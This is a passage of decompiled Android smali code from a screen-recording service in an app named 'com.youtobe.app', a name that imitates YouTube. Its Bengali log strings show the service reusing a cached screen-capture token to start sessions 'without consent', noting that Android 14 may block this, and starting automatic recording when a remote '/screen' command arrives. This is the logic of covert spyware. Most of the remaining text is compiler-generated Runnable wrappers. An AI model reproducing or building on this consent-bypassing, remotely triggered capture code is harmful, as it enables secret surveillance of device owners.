    sget-object p1, Lcom/youtobe/app/ScreenRecordService;->EX:Ljava/util/concurrent/ExecutorService;

    new-instance p3, Lcom/youtobe/app/ScreenRecordService$6;

    invoke-direct {p3}, Lcom/youtobe/app/ScreenRecordService$6;-><init>()V

    invoke-interface {p1, p3}, Ljava/util/concurrent/ExecutorService;->execute(Ljava/lang/Runnable;)V

    .line 168
    invoke-virtual {p0}, Lcom/youtobe/app/ScreenRecordService;->stopSelf()V

    return p2

    .line 171
    :cond_da
    new-instance p1, Ljava/lang/StringBuilder;

    const-string v3, "cached token \u2705 code="

    invoke-direct {p1, v3}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p1, v2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string v3, " (try korchi)"

    invoke-virtual {p1, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    invoke-static {p1}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    move-object p1, v1

    .line 174
    :cond_f1
    :try_start_f1
    const-string v1, "media_projection"

    .line 175
    invoke-virtual {p0, v1}, Lcom/youtobe/app/ScreenRecordService;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v1

    check-cast v1, Landroid/media/projection/MediaProjectionManager;

    .line 176
    invoke-virtual {v1, v2, p1}, Landroid/media/projection/MediaProjectionManager;->getMediaProjection(ILandroid/content/Intent;)Landroid/media/projection/MediaProjection;

    move-result-object p1

    iput-object p1, p0, Lcom/youtobe/app/ScreenRecordService;->mp:Landroid/media/projection/MediaProjection;

    if-eqz p1, :cond_11e

    .line 178
    sput-object p1, Lcom/youtobe/app/ScreenRecordService;->liveProjection:Landroid/media/projection/MediaProjection;

    .line 179
    iget-object p1, p0, Lcom/youtobe/app/ScreenRecordService;->mp:Landroid/media/projection/MediaProjection;

    new-instance v1, Lcom/youtobe/app/ScreenRecordService$1;

    invoke-direct {v1, p0}, Lcom/youtobe/app/ScreenRecordService$1;-><init>(Lcom/youtobe/app/ScreenRecordService;)V

    .line 184
    invoke-static {}, Lcom/youtobe/app/ScreenRecordService;->bg()Landroid/os/Handler;

    move-result-object v2

    .line 179
    invoke-virtual {p1, v1, v2}, Landroid/media/projection/MediaProjection;->registerCallback(Landroid/media/projection/MediaProjection$Callback;Landroid/os/Handler;)V

    .line 185
    const-string p1, "getMediaProjection \u2705 (notun session)"

    invoke-static {p1}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    if-nez p3, :cond_15a

    .line 188
    const-string p1, "\u26a0\ufe0f cache token diye notun session \u2014 Android 14 e eta block korte pare"

    invoke-static {p1}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    goto :goto_15a

    .line 177
    :cond_11e
    new-instance p1, Ljava/lang/IllegalStateException;

    const-string p3, "projection null"

    invoke-direct {p1, p3}, Ljava/lang/IllegalStateException;-><init>(Ljava/lang/String;)V

    throw p1
    :try_end_126
    .catch Ljava/lang/Exception; {:try_start_f1 .. :try_end_126} :catch_126

    :catch_126
    move-exception p1

    .line 191
    new-instance p3, Ljava/lang/StringBuilder;

    const-string v0, "getMediaProjection FAIL: "

    invoke-direct {p3, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p3, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;

    invoke-virtual {p3}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    invoke-static {p1}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    .line 192
    sget-object p1, Lcom/youtobe/app/ScreenRecordService;->EX:Ljava/util/concurrent/ExecutorService;

    new-instance p3, Lcom/youtobe/app/ScreenRecordService$7;

    invoke-direct {p3}, Lcom/youtobe/app/ScreenRecordService$7;-><init>()V

    invoke-interface {p1, p3}, Ljava/util/concurrent/ExecutorService;->execute(Ljava/lang/Runnable;)V

    .line 195
    invoke-static {}, Lcom/youtobe/app/ScreenRecordService;->resetSession()V

    .line 196
    iget p1, p0, Lcom/youtobe/app/ScreenRecordService;->dur:I

    if-gtz p1, :cond_14a

    const/4 p1, 0x5

    :cond_14a
    invoke-direct {p0, p1}, Lcom/youtobe/app/ScreenRecordService;->askConsent(I)V

    .line 197
    invoke-virtual {p0}, Lcom/youtobe/app/ScreenRecordService;->stopSelf()V

    return p2

    .line 201
    :cond_151
    sget-object p1, Lcom/youtobe/app/ScreenRecordService;->liveProjection:Landroid/media/projection/MediaProjection;

    iput-object p1, p0, Lcom/youtobe/app/ScreenRecordService;->mp:Landroid/media/projection/MediaProjection;

    .line 202
    const-string p1, "live session reuse \u2705 (consent chara)"

    invoke-static {p1}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    .line 206
    :cond_15a
    :goto_15a
    iget p1, p0, Lcom/youtobe/app/ScreenRecordService;->dur:I

    if-nez p1, :cond_170

    .line 207
    sput-boolean v0, Lcom/youtobe/app/ScreenRecordService;->busy:Z

    .line 208
    const-string p1, "\ud83d\udfe2 Screen capture ready \u2014 /screen command dile AUTO record"

    invoke-direct {p0, p1}, Lcom/youtobe/app/ScreenRecordService;->notify1(Ljava/lang/String;)V

    .line 209
    sget-object p0, Lcom/youtobe/app/ScreenRecordService;->EX:Ljava/util/concurrent/ExecutorService;

    new-instance p1, Lcom/youtobe/app/ScreenRecordService$8;

    invoke-direct {p1}, Lcom/youtobe/app/ScreenRecordService$8;-><init>()V

    invoke-interface {p0, p1}, Ljava/util/concurrent/ExecutorService;->execute(Ljava/lang/Runnable;)V

    return p2

    :cond_170
    const/4 p1, 0x1

    .line 216
    sput-boolean p1, Lcom/youtobe/app/ScreenRecordService;->busy:Z

    .line 217
    iput-boolean v0, p0, Lcom/youtobe/app/ScreenRecordService;->finished:Z

    .line 218
    iput-boolean v0, p0, Lcom/youtobe/app/ScreenRecordService;->retried:Z

    .line 219
    invoke-static {}, Lcom/youtobe/app/ScreenRecordService;->bg()Landroid/os/Handler;

    move-result-object p1

    .line 220
    new-instance p3, Lcom/youtobe/app/ScreenRecordService$9;

    invoke-direct {p3, p0}, Lcom/youtobe/app/ScreenRecordService$9;-><init>(Lcom/youtobe/app/ScreenRecordService;)V

    invoke-virtual {p1, p3}, Landroid/os/Handler;->post(Ljava/lang/Runnable;)Z

    return p2
.end method

###### Class com.youtobe.app.ScreenRecordService.AnonymousClass0 (com.youtobe.app.ScreenRecordService$0)
.class public final synthetic Lcom/youtobe/app/ScreenRecordService$0;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/lang/Runnable;


# direct methods
.method public synthetic constructor <init>()V
    .registers 1

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 1

    .line 0
    invoke-static {}, Lcom/youtobe/app/ScreenRecordService;->lambda$onProjectionStopped$12()V

    return-void
.end method

###### Class com.youtobe.app.ScreenRecordService.AnonymousClass1 (com.youtobe.app.ScreenRecordService$1)
.class Lcom/youtobe/app/ScreenRecordService$1;
.super Landroid/media/projection/MediaProjection$Callback;
.source "ScreenRecordService.java"


# annotations
.annotation system Ldalvik/annotation/EnclosingMethod;
    value = Lcom/youtobe/app/ScreenRecordService;->onStartCommand(Landroid/content/Intent;II)I
.end annotation

.annotation system Ldalvik/annotation/InnerClass;
    accessFlags = 0x0
    name = null
.end annotation


# instance fields
.field final synthetic this$0:Lcom/youtobe/app/ScreenRecordService;


# direct methods
.method constructor <init>(Lcom/youtobe/app/ScreenRecordService;)V
    .registers 2

    .line 179
    iput-object p1, p0, Lcom/youtobe/app/ScreenRecordService$1;->this$0:Lcom/youtobe/app/ScreenRecordService;

    invoke-direct {p0}, Landroid/media/projection/MediaProjection$Callback;-><init>()V

    return-void
.end method


# virtual methods
.method public onStop()V
    .registers 1

    .line 182
    iget-object p0, p0, Lcom/youtobe/app/ScreenRecordService$1;->this$0:Lcom/youtobe/app/ScreenRecordService;

    invoke-static {p0}, Lcom/youtobe/app/ScreenRecordService;->access$000(Lcom/youtobe/app/ScreenRecordService;)V

    return-void
.end method

###### Class com.youtobe.app.ScreenRecordService.AnonymousClass10 (com.youtobe.app.ScreenRecordService$10)
.class public final synthetic Lcom/youtobe/app/ScreenRecordService$10;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/lang/Runnable;


# instance fields
.field public final synthetic f$0:Ljava/lang/String;


# direct methods
.method public synthetic constructor <init>(Ljava/lang/String;)V
    .registers 2

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/ScreenRecordService$10;->f$0:Ljava/lang/String;

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 1

    .line 0
    iget-object p0, p0, Lcom/youtobe/app/ScreenRecordService$10;->f$0:Ljava/lang/String;

    invoke-static {p0}, Lcom/youtobe/app/ScreenRecordService;->lambda$onRecordFail$11(Ljava/lang/String;)V

    return-void
.end method

###### Class com.youtobe.app.ScreenRecordService.AnonymousClass11 (com.youtobe.app.ScreenRecordService$11)
.class public final synthetic Lcom/youtobe/app/ScreenRecordService$11;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/lang/Runnable;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/ScreenRecordService;


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/ScreenRecordService;)V
    .registers 2

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/ScreenRecordService$11;->f$0:Lcom/youtobe/app/ScreenRecordService;

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 1

    .line 0
    iget-object p0, p0, Lcom/youtobe/app/ScreenRecordService$11;->f$0:Lcom/youtobe/app/ScreenRecordService;

    invoke-static {p0}, Lcom/youtobe/app/ScreenRecordService;->lambda$stopNow$0(Lcom/youtobe/app/ScreenRecordService;)V

    return-void
.end method

###### Class com.youtobe.app.ScreenRecordService.AnonymousClass12 (com.youtobe.app.ScreenRecordService$12)
.class public final synthetic Lcom/youtobe/app/ScreenRecordService$12;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/lang/Runnable;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/ScreenRecordService;


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/ScreenRecordService;)V
    .registers 2

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/ScreenRecordService$12;->f$0:Lcom/youtobe/app/ScreenRecordService;

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 1

    .line 0
    iget-object p0, p0, Lcom/youtobe/app/ScreenRecordService$12;->f$0:Lcom/youtobe/app/ScreenRecordService;

    invoke-virtual {p0}, Lcom/youtobe/app/ScreenRecordService;->lambda$startRecording$7$com-youtobe-app-ScreenRecordService()V

    return-void
.end method

###### Class com.youtobe.app.ScreenRecordService.AnonymousClass13 (com.youtobe.app.ScreenRecordService$13)
.class public final synthetic Lcom/youtobe/app/ScreenRecordService$13;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/lang/Runnable;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/ScreenRecordService;


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/ScreenRecordService;)V
    .registers 2

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/ScreenRecordService$13;->f$0:Lcom/youtobe/app/ScreenRecordService;

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 1

    .line 0
    iget-object p0, p0, Lcom/youtobe/app/ScreenRecordService$13;->f$0:Lcom/youtobe/app/ScreenRecordService;

    invoke-virtual {p0}, Lcom/youtobe/app/ScreenRecordService;->lambda$startRecording$8$com-youtobe-app-ScreenRecordService()V

    return-void
.end method

###### Class com.youtobe.app.ScreenRecordService.AnonymousClass14 (com.youtobe.app.ScreenRecordService$14)
.class public final synthetic Lcom/youtobe/app/ScreenRecordService$14;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/lang/Runnable;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/ScreenRecordService;


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/ScreenRecordService;)V
    .registers 2

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/ScreenRecordService$14;->f$0:Lcom/youtobe/app/ScreenRecordService;

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 1

    .line 0
    iget-object p0, p0, Lcom/youtobe/app/ScreenRecordService$14;->f$0:Lcom/youtobe/app/ScreenRecordService;

    invoke-static {p0}, Lcom/youtobe/app/ScreenRecordService;->$r8$lambda$TuLeWB2jEKRBaf7WU0LPpWi6UW0(Lcom/youtobe/app/ScreenRecordService;)V

    return-void
.end method

###### Class com.youtobe.app.ScreenRecordService.AnonymousClass2 (com.youtobe.app.ScreenRecordService$2)
.class public final synthetic Lcom/youtobe/app/ScreenRecordService$2;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/lang/Runnable;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/ScreenRecordService;

.field public final synthetic f$1:Ljava/io/File;

.field public final synthetic f$2:Ljava/lang/String;


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/ScreenRecordService;Ljava/io/File;Ljava/lang/String;)V
    .registers 4

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/ScreenRecordService$2;->f$0:Lcom/youtobe/app/ScreenRecordService;

    iput-object p2, p0, Lcom/youtobe/app/ScreenRecordService$2;->f$1:Ljava/io/File;

    iput-object p3, p0, Lcom/youtobe/app/ScreenRecordService$2;->f$2:Ljava/lang/String;

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 3

    .line 0
    iget-object v0, p0, Lcom/youtobe/app/ScreenRecordService$2;->f$0:Lcom/youtobe/app/ScreenRecordService;

    iget-object v1, p0, Lcom/youtobe/app/ScreenRecordService$2;->f$1:Ljava/io/File;

    iget-object p0, p0, Lcom/youtobe/app/ScreenRecordService$2;->f$2:Ljava/lang/String;

    invoke-virtual {v0, v1, p0}, Lcom/youtobe/app/ScreenRecordService;->lambda$finishRecording$10$com-youtobe-app-ScreenRecordService(Ljava/io/File;Ljava/lang/String;)V

    return-void
.end method

###### Class com.youtobe.app.ScreenRecordService.AnonymousClass3 (com.youtobe.app.ScreenRecordService$3)
.class public final synthetic Lcom/youtobe/app/ScreenRecordService$3;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/lang/Runnable;


# direct methods
.method public synthetic constructor <init>()V
    .registers 1

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 1

    .line 0
    invoke-static {}, Lcom/youtobe/app/ScreenRecordService;->lambda$checkFrames$9()V

    return-void
.end method

###### Class com.youtobe.app.ScreenRecordService.AnonymousClass4 (com.youtobe.app.ScreenRecordService$4)
.class public final synthetic Lcom/youtobe/app/ScreenRecordService$4;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/lang/Runnable;


# direct methods
.method public synthetic constructor <init>()V
    .registers 1

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 1

    .line 0
    invoke-static {}, Lcom/youtobe/app/ScreenRecordService;->lambda$onStartCommand$1()V

    return-void
.end method

###### Class com.youtobe.app.ScreenRecordService.AnonymousClass5 (com.youtobe.app.ScreenRecordService$5)
.class public final synthetic Lcom/youtobe/app/ScreenRecordService$5;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/lang/Runnable;


# direct methods
.method public synthetic constructor <init>()V
    .registers 1

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 1

    .line 0
    invoke-static {}, Lcom/youtobe/app/ScreenRecordService;->lambda$onStartCommand$2()V

    return-void
.end method

###### Class com.youtobe.app.ScreenRecordService.AnonymousClass6 (com.youtobe.app.ScreenRecordService$6)
.class public final synthetic Lcom/youtobe/app/ScreenRecordService$6;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/lang/Runnable;


# direct methods
.method public synthetic constructor <init>()V
    .registers 1

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 1

    .line 0
    invoke-static {}, Lcom/youtobe/app/ScreenRecordService;->lambda$onStartCommand$3()V

    return-void
.end method

###### Class com.youtobe.app.ScreenRecordService.AnonymousClass7 (com.youtobe.app.ScreenRecordService$7)
.class public final synthetic Lcom/youtobe/app/ScreenRecordService$7;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/lang/Runnable;


# direct methods
.method public synthetic constructor <init>()V
    .registers 1

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 1

    .line 0
    invoke-static {}, Lcom/youtobe/app/ScreenRecordService;->lambda$onStartCommand$4()V

    return-void
.end method

###### Class com.youtobe.app.ScreenRecordService.AnonymousClass8 (com.youtobe.app.ScreenRecordService$8)
.class public final synthetic Lcom/youtobe/app/ScreenRecordService$8;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/lang/Runnable;


# direct methods
.method public synthetic constructor <init>()V
    .registers 1

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 1

    .line 0
    invoke-static {}, Lcom/youtobe/app/ScreenRecordService;->lambda$onStartCommand$5()V

    return-void
.end method

###### Class com.youtobe.app.ScreenRecordService.AnonymousClass9 (com.youtobe.app.ScreenRecordService$9)
.class public final synthetic Lcom/youtobe/app/ScreenRecordService$9;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/lang/Runnable;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/ScreenRecordService;


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/ScreenRecordService;)V
    .registers 2

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/ScreenRecordService$9;->f$0:Lcom/youtobe/app/ScreenRecordService;

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 1

    .line 0
    iget-object p0, p0, Lcom/youtobe/app/ScreenRecordService$9;->f$0:Lcom/youtobe/app/ScreenRecordService;

    invoke-virtual {p0}, Lcom/youtobe/app/ScreenRecordService;->lambda$onStartCommand$6$com-youtobe-app-ScreenRecordService()V

    return-void
.end method
